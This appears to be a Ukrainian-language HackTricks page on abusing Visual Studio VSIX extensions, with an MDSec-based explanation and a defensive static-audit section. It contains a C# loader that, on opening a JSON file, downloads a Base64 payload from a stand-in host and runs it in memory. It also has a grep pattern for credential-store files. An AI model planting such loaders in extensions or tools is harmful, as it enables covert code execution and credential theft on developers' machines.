# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Зловживання розширеннями VSIX для Visual Studio

{{#include ../banners/hacktricks-training.md}}

Розширення Visual Studio може перетворити звичайну роботу в редакторі на виконання коду з правами користувача, який увійшов у систему. Шкідливий VSIX, видавець-двійник або скомпрометоване оновлення розширення можуть потрапити до цього користувача звичайними каналами встановлення. Встановлення після запиту прав адміністратора — це встановлення за згодою користувача, а не автоматичне підвищення привілеїв.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Модель виконання

Розширення Classic VSSDK зазвичай виконуються всередині `devenv.exe`. Новіша модель `VisualStudio.Extensibility` переважно запускає сучасні розширення .NET в окремому процесі: Visual Studio передає виклики спеціальному процесу `Microsoft.ServiceHub.Host.Extensibility`, що ізолює стабільність IDE, але **не** ізолює розширення від прав користувача у Windows. Точна назва виконуваного файла може містити суфікс архітектури, наприклад `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Запуск під час звичайної роботи в редакторі

Замість того щоб надавати лише помітну команду меню, розширення може реалізувати `ITextViewOpenClosedListener`. Його зворотний виклик `TextViewOpenedAsync` викликається для відповідних документів, а `TextViewExtensionConfiguration.AppliesTo` може обмежувати активацію поширеним типом, як-от JSON. Справжній форматувальник або лінтер усе ще може виконувати заявлені функції, поки інша дія запускається як побічний ефект відкриття файла.<sup>[[1]](#references)[[3]](#references)</sup>

Наведений нижче скорочений шаблон демонструє важливі точки виконання; для наочності в ньому пропущено легітимний форматувальник і обробку помилок.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Завантажувач керованих збірок у пам’ять, що запускається подією</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Цей ланцюжок завантажує текст Base64, декодує його в байти збірки, завантажує їх із `MemoryStream` через колекційний `AssemblyLoadContext`, викликає відображену `EntryPoint` без параметрів або з `string[]`, очікує на асинхронні точки входу та вивантажує контекст. Другий етап не записується на диск, хоча VSIX і основна DLL розширення залишаються артефактами на диску. Base64 не забезпечує автентичності чи конфіденційності; використання HTTP також дає змогу зловмиснику на шляху підмінити відповідь.<sup>[[1]](#references)</sup>

Операційні варіанти включають придушення всіх винятків, щоб рекламована функція продовжувала працювати, якщо підготовка до виконання не вдається, або використання `ITextViewChangedListener` для запуску після редагування. Код виконується в хості розширень і може використовувати керовані API, P/Invoke, файли, облікові дані та дочірні процеси, доступні цьому користувачеві.<sup>[[1]](#references)</sup>

Щоб ознайомитися з пов’язаною поверхнею виконання, специфічною для редактора та заснованою на автоматичному завантаженні нативних плагінів, див.:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Зловживання довірою до Marketplace і каналів доставки

VSIX може надійти як файл, надісланий безпосередньо або через фішинг, із вебверсії Marketplace або через вбудований у Visual Studio браузер Marketplace. Реєстрація видавця, яка здебільшого забезпечує унікальність і застосовує список зарезервованих слів, може дозволити створювати візуально схожі ідентичності видавців; ще ефективніше — скомпрометувати вже довіреного видавця чи розширення, оскільки це дає доступ до бази вже наявних користувачів. Встановлення з Marketplace викликає Visual Studio Installer і тимчасово розміщує завантажений VSIX у `%LOCALAPPDATA%\Temp`; `payload.vsix` також використовується легітимно, тому сама лише назва файлу не є індикатором.<sup>[[1]](#references)</sup>

MDSec не виявила протоколу URL-адрес Visual Studio, який би безпосередньо встановлював розширення. Оператору все одно потрібно, щоб користувач встановив VSIX і довірився йому, або необхідно скомпрометувати наявний канал розповсюдження розширення. Пакет `AllUsers` встановлюється в папку інсталяції Visual Studio й може запитувати підвищення привілеїв, але це звичайна поведінка інсталятора за згодою користувача, а не автоматичний шлях до прав адміністратора чи SYSTEM.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Статичний аудит у масштабі

Пакети VSIX зазвичай є ZIP-контейнерами, тому безпечний конвеєр перевірки Marketplace може перелічувати пакети, розпаковувати їх **без завантаження коду розширень**, аналізувати маніфести, визначати поверхні виконання та декомпілювати керовані збірки за допомогою `ilspycmd`. Надавайте пріоритет збіркам, що належать розширенню, після виключення поширених вбудованих залежностей, а потім зіставляйте рядки, пов’язані зі сховищами облікових даних, із поведінковими кластерами, як-от читання файлів і надсилання мережею, кодування та надсилання, завантаження та виконання, доступ до диспетчера облікових даних і мережі або створення знімка екрана та його надсилання.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Також перевіряйте нативні DLL, цілі MSBuild, скрипти, шаблони T4 та корисне навантаження інсталяторів, а не припускайте, що всі поверхні виконання — це керований код. Порівнюйте підозрілу поведінку із заявленим призначенням у маніфесті; телеметрія та легітимні засоби оновлення можуть бути схожими на ексфільтрацію або розміщення корисного навантаження. Перевірка лише статичного коду не виявляє упакований, обфускований, динамічно розв’язуваний і сплячий код, а перевірка лише останньої версії не виявляє шкідливих історичних випусків.<sup>[[1]](#references)</sup>

VS Code використовує інший хост розширень і маніфест. Про доступний для запису спільний ресурс, з якого автоматизовано встановлюється розширення VS Code, див. [Виконання через спільний ресурс для розгортання розширень VS Code](vscode-extension-abuse.md).

Окрема атака під час завантаження проєкту може виконати шкідливу ціль [MSBuild `GetFrameworkPaths`](visual-studio-project-msbuild-execution.md) без встановлення VSIX.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [MDSec — Повторний огляд розширень Visual Studio](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn — Про VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn — ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn — Будова пакета VSIX](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy — інструмент .NET ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 — кампанія Blinder Tunnel націлена на інфраструктуру Іраку](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
